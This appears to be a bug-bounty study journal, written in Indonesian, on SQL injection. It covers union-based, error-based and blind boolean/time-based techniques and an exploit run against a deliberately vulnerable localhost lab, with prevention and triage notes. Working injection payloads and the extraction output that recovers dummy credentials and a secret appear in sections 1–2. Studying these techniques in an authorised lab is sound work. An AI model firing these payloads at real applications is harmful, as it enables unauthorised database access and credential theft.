# Bounty-Security — Hari 1, Ronde 1, Lesson 3

**Topik:** SQL injection: union-based, error-based, dan blind (boolean/time)
**Jalur:** Web — Injeksi & XSS (jalur 3 dari 8) · **Tanggal:** Minggu, 22 Nov 2026
**Status:** SELESAI — dipelajari + dibuktikan di lab localhost (lihat bukti run di bawah)
**File lab:** `lab-03/app.py`, `lab-03/exploit.py`, `lab-03/README.md`, `lab-03/lab.db`

> ATURAN KERAS Space: teknik ini HANYA dipraktikkan di lab pribadi
> (localhost, aplikasi + DB milik sendiri) atau aset yang secara eksplisit
> in-scope pada program bounty yang mengizinkan. Tidak ada scan/test
> terhadap target apa pun di luar lab dalam pelajaran ini.

---

## 1. Riset dari sumber nyata

Dibaca 22 Nov 2026 (halaman PortSwigger diambil utuh via browser; ringkasan
di bawah adalah parafrase + kutipan singkat, bukan salinan halaman).

### 1.1 PortSwigger Web Security Academy — SQL Injection (umum)

- URL: https://portswigger.net/web-security/sql-injection
- Definisi (PortSwigger): *"SQL injection (SQLi) is a web security
  vulnerability that allows an attacker to interfere with the queries that
  an application makes to its database."* — penyerang bisa melihat data
  yang seharusnya tidak bisa ia akses, dan dalam banyak kasus mengubah /
  menghapusnya, bahkan mengompromikan server di belakangnya.
- Cara deteksi manual menurut PortSwigger: kirim karakter `'` dan cari
  error/anomali; kirim sintaks SQL yang bernilai sama vs berbeda dari nilai
  asal dan cari perbedaan sistematis di respons; kondisi boolean
  `OR 1=1` vs `OR 1=2`; payload pemicu time delay; payload OAST.
- Pencegahan (satu-satunya yang ditekankan): **parameterized queries /
  prepared statements** — input pengguna tidak pernah menjadi bagian dari
  struktur query. Untuk bagian query yang tidak bisa diparameterisasi
  (nama tabel/kolom, `ORDER BY`), pakai allowlist nilai yang diizinkan.

### 1.2 PortSwigger — SQL injection UNION attacks

- URL: https://portswigger.net/web-security/sql-injection/union-attacks
- Syarat UNION bekerja: (1) kedua query mengembalikan **jumlah kolom yang
  sama**; (2) **tipe data tiap kolom kompatibel**.
- Menentukan jumlah kolom — dua cara:
  - `ORDER BY` bertingkat (`' ORDER BY 1--`, `2--`, …) sampai error
    ("out of range") — itulah jumlah kolomnya.
  - `UNION SELECT NULL, NULL, …` dengan jumlah NULL bertambah sampai tidak
    error; `NULL` dipakai karena konvertibel ke semua tipe data.
- Menentukan kolom yang bisa menampung string: ganti satu NULL demi satu
  dengan string `'a'` (`' UNION SELECT 'a',NULL,NULL--`, lalu
  `NULL,'a',NULL`, …). Kolom yang tidak kompatibel melempar error konversi
  (mis. `Conversion failed when converting the varchar value 'a' to data
  type int`); kolom yang menampilkan string itu adalah jalur ekstraksi.
- Ekstraksi: `' UNION SELECT username, password FROM users--` — bila hanya
  satu kolom teks tersedia, gabungkan nilai dengan operator konkatenasi
  (`||` di Oracle/Postgres/SQLite, `+`/fungsi lain di DBMS lain) plus
  pemisah, mis. `username || '~' || password`.
- Catatan sintaks per-DB: Oracle wajib `FROM DUAL`; MySQL butuh spasi
  setelah `--` (atau pakai `#` sebagai komentar).
- **Kapan dipakai:** hanya bila hasil query **ditampilkan di respons**
  (in-band). Ini teknik tercepat — satu request bisa membocorkan satu tabel
  penuh — tapi butuh enum jumlah kolom + kolom teks dulu, dan butuh tahu
  (atau menebak lewat `information_schema`) nama tabel/kolom.

### 1.3 PortSwigger — Blind SQL injection (boolean, error, time)

- URL: https://portswigger.net/web-security/sql-injection/blind
- Definisi: blind SQLi = aplikasi rentan, tapi respons HTTP **tidak
  mengandung hasil query maupun detail error DB**. Teknik UNION tidak
  efektif di sini; yang tersisa adalah kanal tidak langsung.
- **Boolean / conditional responses:** aplikasi berperilaku berbeda
  tergantung query mengembalikan baris atau tidak (contoh PortSwigger:
  cookie `TrackingId` → pesan "Welcome back" hanya bila baris ditemukan).
  `xyz' AND '1'='1` → "Welcome back"; `xyz' AND '1'='2` → tidak.
  Dari satu bit true/false ini, data diekstrak satu karakter demi satu:
  `xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username =
  'Administrator'), 1, 1) > 'm` — lalu persempit dengan binary search
  sampai karakter ketemu, ulangi per posisi.
- **Conditional errors:** bila respons tidak berubah apa pun, buat error
  HANYA bila kondisi benar, mis. `CASE WHEN (1=1) THEN 1/0 ELSE 'a' END`
  (divide-by-zero). Error → perbedaan respons → oracle boolean.
- **Verbose error messages:** bila error DB bocor, paksa data masuk ke
  teks error — mis. `CAST((SELECT example_column FROM example_table) AS
  int)` menghasilkan `ERROR: invalid input syntax for type integer:
  "Example data"`. Ini mengubah blind menjadi visible.
- **Time delays:** bila error pun ditangani rapi, jadikan **waktu respons**
  sebagai oracle — delay hanya bila kondisi benar. Contoh MSSQL:
  `'; IF (1=1) WAITFOR DELAY '0:0:10'--` (delay 10 dtk) vs `IF (1=2)`
  (instan). Postgres: `pg_sleep(n)`; MySQL: `SLEEP(n)`.
- **Kapan dipakai:** boolean bila ada perbedaan respons yang dapat
  diamati; conditional-error bila respons sama tapi error membedakan;
  time bila keduanya tidak ada; OAST (DNS/HTTP callback, mis. via Burp
  Collaborator) bila query berjalan asinkron — di luar cakupan lesson ini,
  dicatat sebagai pendalaman.

### 1.4 OWASP — SQL Injection Prevention Cheat Sheet

- URL: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet
- Inti: SQL injection terjadi ketika data tak tepercaya menjadi bagian dari
  sintaks SQL. Penyelesaian: pisahkan struktur SQL dari nilainya —
  **parameterized queries** untuk nilai dinamis; **allowlist ketat** untuk
  nama tabel/kolom/sort direction yang tidak bisa diparameterisasi.
  Mengandalkan escaping manual sangat tidak dianjurkan (rawan salah).
- URL pendamping: https://cheatsheetseries.owasp.org/cheatsheets/Query_Parameterization_Cheat_Sheet.html
  (contoh prepared statement Java/.NET/Ruby/PHP/dll. — intinya sama:
  parameterisasi dilakukan **di server**).
- Referensi pengujian (WSTG): https://wstg.owasp.org/latest/4-Web_Application_Security_Testing/07-Injection/05.4-PostgreSQL/
  (contoh Postgres: `UNION ALL SELECT NULL,version(),NULL`, blind dengan
  `LENGTH`/`SUBSTR`/`pg_sleep`).

### 1.5 Ringkasan kapan memakai apa

| Teknik | Syarat | Kecepatan | Dipakai bila… |
|---|---|---|---|
| Union-based | Hasil query tampil di respons | Cepat (satu request = banyak baris) | Ada output terlihat; enum kolom + kolom teks dulu |
| Error-based (verbose) | Pesan error DB bocor ke respons | Cepat (data langsung di error) | Error menampilkan nilai (CAST/extractvalue/json path) |
| Error-based (conditional) | Error membedakan respons, isi tidak tampil | Lambat (1 bit/request) | Respons sama, tapi error vs tidak-error berbeda |
| Blind boolean | Ada perbedaan respons true/false | Lambat (binary search ~7 req/karakter) | Tidak ada output & tidak ada error |
| Blind time-based | Query dieksekusi sinkron | Paling lambat (delay per request) | Tidak ada perbedaan respons sama sekali |

Semuanya mengeksploitasi **akar yang sama** (input ditempel ke string
SQL) dan semuanya mati oleh **perbaikan yang sama** (parameterized query).
Itu sebabnya triager tidak menilai "tekniknya keren", tapi "apakah input
bisa mengubah struktur query".

---

## 2. Lab nyata (localhost, aplikasi + DB milik sendiri)

### 2.1 Yang dibangun

- `lab-03/app.py` — Python stdlib saja (`http.server` + `sqlite3`), tanpa
  framework dan tanpa tool luar. Jalan di `http://127.0.0.1:8765/`.
- Query rentan (sengaja): 
  `SELECT id, name, price FROM products WHERE name LIKE '%{q}%'`
  dengan `q` ditempel langsung dari parameter URL.
- Error DB ditampilkan verbatim di HTTP 500 (sengaja — ini yang
  memungkinkan error-based).
- Database `lab.db` (dibuat ulang tiap start), 3 tabel:
  - `products` — Kopi Arabika, Teh Melati, Gula Aren, Madu Hutan,
    Cokelat Batang (yang tampil di pencarian normal).
  - `users` — kredensial **dummy**: `administrator:s3cure-admin-99`,
    `wiener:bluecheese`, `carlos:montoya`.
  - `secrets` — "API key dummy" target ekstraksi: `S3cr3t-L4b-2026`.
- Endpoint pembanding `/aman?q=...` — query berparameter
  (`WHERE name LIKE ?`), payload yang sama menjadi string biasa.
- `lab-03/exploit.py` — pembuktian lewat **HTTP saja** (urllib); tidak
  pernah membaca DB secara langsung. Menjalankan 6 tahap ber-assert
  (gagal = exit non-zero).

### 2.2 Substitusi yang dipakai (dicatat jujur — bukan klaim tool yang tidak ada)

- **Tidak dipakai:** sqlmap, Burp Suite. Semua payload ditulis manual,
  semua request via `urllib`. (sqlmap/Burp adalah alat bantu otomasi untuk
  teknik yang sama; lesson ini membuktikan tekniknya dengan tangan.)
- **SQLite tidak punya `SLEEP()`/`pg_sleep()`** → lab mendaftarkan fungsi
  SQL `sleep_ms(n)` (Python `time.sleep`) di `app.py` untuk demo
  time-based. Ini substitusi lab, bukan perilaku SQLite bawaan.
- **SQLite tidak punya error `CAST(x AS int)` / `1/0`** — keduanya
  mengembalikan NULL, bukan error (diverifikasi langsung sebelum lab:
  `SELECT CASE WHEN 1=1 THEN 1/0 ELSE 'a' END` → `NULL`). Jadi trik
  error-based PortSwigger yang memakai `CAST`/`1/0` tidak berlaku di
  SQLite. Error-based di lab ini memakai fungsi **bawaan SQLite**
  `json_extract()`: bila argumen path bukan path JSON yang valid, SQLite
  melempar error `bad JSON path: '<path>'` — dan karena path diisi dari
  subquery, **isi secret ikut tercetak di pesan error**. Mekanismenya sama
  persis dengan `CAST` (Postgres) / `extractvalue()` (MySQL): nilai
  dipaksa masuk ke teks error. Primitifnya disesuaikan engine; konsepnya
  tidak berubah. Conditional-error memakai `CASE WHEN … THEN
  json_extract(1, '!') ELSE 1 END` dengan cara yang sama.

### 2.3 Output asli run exploit (22 Nov 2026, ~10:20 WIB)

Server:

```
[lab-03] Toko rentan jalan di http://127.0.0.1:8765/  (Ctrl-C berhenti)
[lab-03] DB: /home/hatch/workspace/brio-belajar/bounty-security/2026-11-22/lab-03/lab.db  (dibuat ulang tiap start)
curl / => HTTP 200
curl /search?q=Kopi => HTTP 200
```

`python3 exploit.py` — exit code **0** (semua assert lulus):

```
======================================================================
LAB-03 exploit — target HANYA http://127.0.0.1:8765 (aplikasi sendiri)
======================================================================

--- 0. Baseline: /search?q=Kopi (perilaku normal) ---
HTTP 200  (0.03 dtk)
<ul><li>#1 — Kopi Arabika — Rp45000</li>

--- 1a. UNION: hitung kolom ---
ORDER BY 3 -> HTTP 200 (tidak error = kolom ke-3 ada)
ORDER BY 4 -> HTTP 500 (error = hanya 3 kolom)
UNION SELECT NULL,NULL,NULL -> HTTP 200 (200 = jumlah kolom cocok)

--- 1c. UNION: ekstrak users (username:password) ---
HTTP 200
<ul><li>#None — administrator:s3cure-admin-99 — RpNone</li><li>#None — carlos:montoya — RpNone</li><li>#None — wiener:bluecheese — RpNone</li><li>#1 — Kopi Arabika — Rp45000</li><li>#2 — Teh Melati — Rp25000</li><li>#3 — Gula Aren — Rp30000</li><li>#4 — Madu Hutan — Rp85000</li><li>#5 — Cokelat Batang — Rp20000</li>

--- 1d. UNION: ekstrak secrets ---
HTTP 200
<ul><li>#None — S3cr3t-L4b-2026 — RpNone</li><li>#1 — Kopi Arabika — Rp45000</li><li>#2 — Teh Melati — Rp25000</li><li>#3 — Gula Aren — Rp30000</li><li>#4 — Madu Hutan — Rp85000</li><li>#5 — Cokelat Batang — Rp20000</li>
=> UNION-BASED TERBUKTI: isi tabel lain tampil di respons pencarian.

--- 2a. ERROR-BASED: secret bocor di pesan error ---
HTTP 500
<pre>bad JSON path: 'S3cr3t-L4b-2026'
=> ERROR-BASED TERBUKTI: secret ada di dalam teks error HTTP 500.

--- 2b. ERROR-BASED: conditional-error oracle ---
kondisi BENAR (huruf ke-1 = 'S') -> HTTP 500 (error = kondisi benar)
kondisi SALAH (huruf ke-1 = 'Z') -> HTTP 200 (200, produk tampil = kondisi salah)
=> CONDITIONAL-ERROR ORACLE TERBUKTI: benar/salah dibedakan dari error.

--- 3. BLIND BOOLEAN: ekstrak secret karakter-per-karakter ---
panjang secret (via oracle LENGTH): 15
  posisi  1: 'S'  (sejauh ini: S)
  posisi  2: '3'  (sejauh ini: S3)
  posisi  3: 'c'  (sejauh ini: S3c)
  posisi  4: 'r'  (sejauh ini: S3cr)
  posisi  5: '3'  (sejauh ini: S3cr3)
  posisi  6: 't'  (sejauh ini: S3cr3t)
  posisi  7: '-'  (sejauh ini: S3cr3t-)
  posisi  8: 'L'  (sejauh ini: S3cr3t-L)
  posisi  9: '4'  (sejauh ini: S3cr3t-L4)
  posisi 10: 'b'  (sejauh ini: S3cr3t-L4b)
  posisi 11: '-'  (sejauh ini: S3cr3t-L4b-)
  posisi 12: '2'  (sejauh ini: S3cr3t-L4b-2)
  posisi 13: '0'  (sejauh ini: S3cr3t-L4b-20)
  posisi 14: '2'  (sejauh ini: S3cr3t-L4b-202)
  posisi 15: '6'  (sejauh ini: S3cr3t-L4b-2026)

Secret hasil blind-boolean: S3cr3t-L4b-2026
=> BLIND BOOLEAN TERBUKTI: cocok dengan hasil union & error-based.

--- 4. (Bonus) BLIND TIME-BASED: kondisi benar = lambat ---
huruf ke-1 = 'S' (benar) -> 0.80 dtk  (delay terlihat)
huruf ke-1 = 'Z' (salah) -> 0.00 dtk  (instan)
=> TIME-BASED TERBUKTI: waktu respons membedakan benar/salah.

--- 5. PEMBANDING: /aman (parameterized query) ---
payload UNION ke /aman -> HTTP 200, produk tampil: False, username bocor: False
payload error-based ke /aman -> HTTP 200, secret bocor: False
=> PERBAIKAN TERBUKTI: parameterized query membuat SEMUA payload di atas menjadi string pencarian biasa yang tidak cocok.

======================================================================
SEMUA PEMBUKTIAN LULUS (union, error-based, blind boolean, time-based)
Target: hanya localhost — aplikasi + DB milik sendiri.
======================================================================
```

### 2.4 Payload kunci (yang benar-benar dikirim exploit.py)

```
# Union — hitung kolom, lalu ekstrak tabel lain:
' ORDER BY 3--          -> 200   |   ' ORDER BY 4--  -> 500
' UNION SELECT NULL, username||':'||password, NULL FROM users--
' UNION SELECT NULL, secret, NULL FROM secrets--

# Error-based — secret tercetak di pesan error:
' UNION SELECT json_extract(1,(SELECT secret FROM secrets WHERE id=1)), NULL, NULL--
#   -> HTTP 500, body: bad JSON path: 'S3cr3t-L4b-2026'

# Error-based conditional — error hanya bila kondisi benar:
' AND (SELECT CASE WHEN (SELECT substr(secret,1,1) FROM secrets WHERE id=1)='S'
      THEN json_extract(1,char(33)) ELSE 1 END) = 1--
#   'S' -> 500  |  'Z' -> 200

# Blind boolean — binary search per karakter (oracle: produk tampil / kosong):
' AND (SELECT substr(secret,1,1) FROM secrets WHERE id=1) > 'm'--
#   -> 15 karakter terekstrak, hasil: S3cr3t-L4b-2026

# Blind time-based — delay hanya bila kondisi benar:
' AND (SELECT CASE WHEN (SELECT substr(secret,1,1) FROM secrets WHERE id=1)='S'
      THEN sleep_ms(800) ELSE sleep_ms(0) END)--
#   'S' -> 0,80 dtk  |  'Z' -> 0,00 dtk
```

### 2.5 Yang dibuktikan — dan yang TIDAK

- TERBUKTI: keempat teknik bekerja terhadap aplikasi rentan milik sendiri,
  dan hasil ketiganya **saling mengonfirmasi** (union, error-based, dan
  blind boolean semuanya menghasilkan `S3cr3t-L4b-2026` yang sama).
- TERBUKTI: parameterized query (`/aman`) menutup semuanya sekaligus.
- TIDAK dibuktikan di sini (di luar lesson): bypass WAF/filter, second-order
  SQLi, out-of-band (OAST/DNS), dan ekstraksi via `information_schema`
  (SQLite memakai `sqlite_master` — dicatat untuk pendalaman, bukan
  dipraktikkan di lesson ini).

---

## 3. Jurnal

### 3.1 Konsep inti (yang harus bisa dijelaskan ulang)

SQL injection bukan "meretas database" — melainkan **input pengguna yang
diperlakukan sebagai kode SQL**. Aplikasi membangun query dengan
konkatenasi string (`"... LIKE '%" + input + "%'"`), sehingga penyerang
bisa menutup string (`'`), menyisipkan sintaksnya sendiri, lalu
mengomentari sisa query (`--`). Setelah titik itu, pertanyaannya hanya:
**kanal apa yang tersedia untuk membaca jawaban database?**

- Ada output → UNION (baca langsung).
- Ada error → error-based (baca dari pesan error, atau jadikan error
  sebagai oracle true/false).
- Tidak ada keduanya, tapi ada perbedaan perilaku → blind boolean.
- Tidak ada perbedaan apa pun kecuali waktu → blind time-based.

Satu bit informasi per request sudah cukup untuk membaca seluruh database
— hanya soal jumlah request. Binary search mengubah 95 tebakan per
karakter menjadi ~7 (rentang ASCII printable 32–126).

### 3.2 Prasyarat

- Memahami SQL dasar: `SELECT`/`WHERE`/`UNION`, string literal `'...'`,
  komentar `--`, fungsi `substr()`/`length()`, `CASE WHEN`.
- Memahami HTTP dasar: parameter query, beda respons 200 vs 500, beda
  isi respons (ada produk vs kosong), waktu respons.
- Memahami cara kerja aplikasi target: query apa yang dibangun dari input
  mana (tanpa ini, payload adalah tebak-tebakan).
- Mengetahui engine DB target (sintaks delay, konkatenasi, dan primitif
  error berbeda per engine: `pg_sleep` vs `SLEEP()` vs `WAITFOR DELAY`;
  `||` vs `+`; `CAST` vs `extractvalue()` vs `json_extract()`).
- Lingkungan latihan yang sah: lab sendiri / PortSwigger Academy /
  aset in-scope (lihat kuis).

### 3.3 Dampak realistis

- **Kerahasiaan:** kredensial, token/API key, data pribadi, kartu
  pembayaran — satu endpoint pencarian yang injectable bisa membocorkan
  seluruh isi database yang dapat diakses user DB aplikasi.
- **Integritas:** bila query yang sama dipakai di `UPDATE`/`DELETE`,
  kondisi `OR 1=1` yang "kelihatan tidak berbahaya" bisa mengubah /
  menghapus data massal (peringatan eksplisit PortSwigger).
- **Ketersediaan & eskalasi:** SQLi dipakai dalam banyak pelanggaran data
  besar; dalam beberapa kasus penyerang mendapat backdoor persisten yang
  lama tidak terdeteksi, plus denda regulasi dan kerusakan reputasi.
- **Kenapa blind tetap berbahaya:** "tidak ada output" bukan berarti
  "tidak ada celah" — blind boolean/time hanya lebih lambat, dan
  otomasi (script, bukan tangan) menutup selisih kecepatan itu. Laporan
  yang menulis "tidak bisa dieksploitasi karena tidak ada output" adalah
  kesalahan triase klasik.

### 3.4 Bagaimana triager memvalidasi temuan (untuk bounty)

1. **Reproduksi di scope:** ulangi payload persis seperti di laporan, di
   aset yang in-scope, tanpa mengubah data (pakai `SELECT`-only; jangan
   `UPDATE`/`DELETE`/`DROP` — dan jangan pernah `OR 1=1` sembarangan,
   karena bisa menyentuh query tulis).
2. **Buktikan injeksi, bukan anomali:** tunjukkan pasangan true/false
   yang konsisten (`AND 1=1` vs `AND 1=2`, atau delay vs instan) — satu
   error acak bukan bukti.
3. **Buktikan dampak minimal yang cukup:** ekstrak satu nilai non-sensitif
   yang membuktikan akses baca lintas tabel (mis. `version()` / nama
   tabel), BUKAN membocorkan isi tabel kredensial lengkap ke laporan.
   Jangan pernah menulis secret/password asli ke laporan (aturan
   'never redact' TIDAK diadopsi — secret tidak boleh ditulis ke laporan).
4. **Klasifikasi:** CWE-89, Injection (OWASP Top 10 A05:2025 — dulu A03).
   Severity naik bila: data sensitif terbukti terbaca, user DB punya hak
   tulis, atau ada jalan eskalasi (baca file, RCE).
5. **Perbaikan yang direkomendasikan:** parameterized query (bukti lab:
   `/aman` menutup semua payload), plus defense-in-depth: user DB dengan
   hak minimal (least privilege), error generik ke pengguna (jangan
   bocorkan pesan DB), dan allowlist untuk identifier dinamis.
6. **Yang membuat laporan DITOLAK:** tidak bisa direproduksi; payload
   hanya menghasilkan error tanpa membuktikan kontrol atas query; testing
   di luar scope; atau data yang diekstrak melebihi yang diperlukan
   (over-extraction).

### 3.5 Yang masih harus dipelajari (pendalaman, bukan lesson ini)

- Enum skema SQLite (`sqlite_master`) vs `information_schema` (MySQL/Postgres).
- Out-of-band exfiltration (OAST/DNS) dan kapan ia satu-satunya jalan.
- Second-order SQLi (input tersimpan, dieksekusi di request lain).
- Filter/WAF bypass (encoding, komentar inline, dsb.) — hanya di lab.
- Otomasi ekstraksi blind (scripting binary search; kapan memakai sqlmap
  dan kapan tidak — sqlmap mempercepat, tapi triager tetap harus paham
  payload manualnya).

---

## 4. Kuis Space

**Pertanyaan:** Di mana satu-satunya tempat yang sah untuk mempraktikkan
teknik ini di luar lab pribadi?

- 0 = Situs publik mana pun
- 1 = Aset yang secara eksplisit in-scope pada program bounty yang mengizinkan
- 2 = Situs perusahaan besar
- 3 = Di mana pun selama pakai VPN

**Jawaban: opsi 1.**

Alasan: otorisasi adalah satu-satunya pembeda antara pengujian keamanan
dan serangan. Situs publik (0) dan perusahaan besar (2) tidak memberi izin
hanya karena mereka besar/publik; VPN (3) hanya menyembunyikan asal,
bukan memberi izin. Yang sah: lab milik sendiri, lab latihan resmi
(PortSwigger Academy), atau aset yang tertulis in-scope di program bounty
yang secara eksplisit mengizinkan pengujian — dan tetap di dalam aturan
program itu (jenis pengujian yang diizinkan, larangan merusak data, dan
batas ekstraksi). Semua praktik lesson ini dilakukan di localhost, sesuai
aturan itu.

---

## 5. Referensi

1. PortSwigger — What is SQL Injection? https://portswigger.net/web-security/sql-injection
2. PortSwigger — SQL injection UNION attacks https://portswigger.net/web-security/sql-injection/union-attacks
3. PortSwigger — Blind SQL injection https://portswigger.net/web-security/sql-injection/blind
4. OWASP — SQL Injection Prevention Cheat Sheet https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet
5. OWASP — Query Parameterization Cheat Sheet https://cheatsheetseries.owasp.org/cheatsheets/Query_Parameterization_Cheat_Sheet.html
6. OWASP WSTG — Testing for SQL Injection (PostgreSQL) https://wstg.owasp.org/latest/4-Web_Application_Security_Testing/07-Injection/05.4-PostgreSQL/
7. Lab lokal: `lab-03/app.py`, `lab-03/exploit.py`, `lab-03/README.md`
